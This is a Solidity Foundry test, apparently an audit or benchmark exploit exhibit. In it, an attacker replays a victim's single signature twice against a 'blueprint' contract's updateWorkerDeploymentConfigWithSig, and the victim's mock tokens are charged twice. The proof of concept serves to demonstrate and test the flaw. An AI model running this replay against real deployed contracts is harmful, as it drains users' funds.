// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_105_L11_r1 is ExhibitHarness {
    address constant FEE = address(0xFEE);
    address constant ATTACKER = address(0xCAFE);
    uint256 constant CREATE_COST = 100e18;
    uint256 constant UPDATE_COST = 50e18;
    uint256 constant PK = 0xA11CE;

    function exploit() internal override {
        address victim = vm.addr(PK);
        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupProtocol();
        _fundAndApprove(victim);

        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, "proposal", workerAddress, "server", address(mockToken)
        );

        string memory updated = "updated";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, updated, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 balBefore = mockToken.balanceOf(victim);
        vm.startPrank(ATTACKER);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, updated, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, updated, sig);
        vm.stopPrank();
        uint256 balAfter = mockToken.balanceOf(victim);

        assertEq(balBefore - balAfter, 2 * UPDATE_COST, "signature replay did not charge twice");
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CREATE_COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
        blueprint.setFeeCollectionWalletAddress(FEE);
    }

    function _fundAndApprove(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
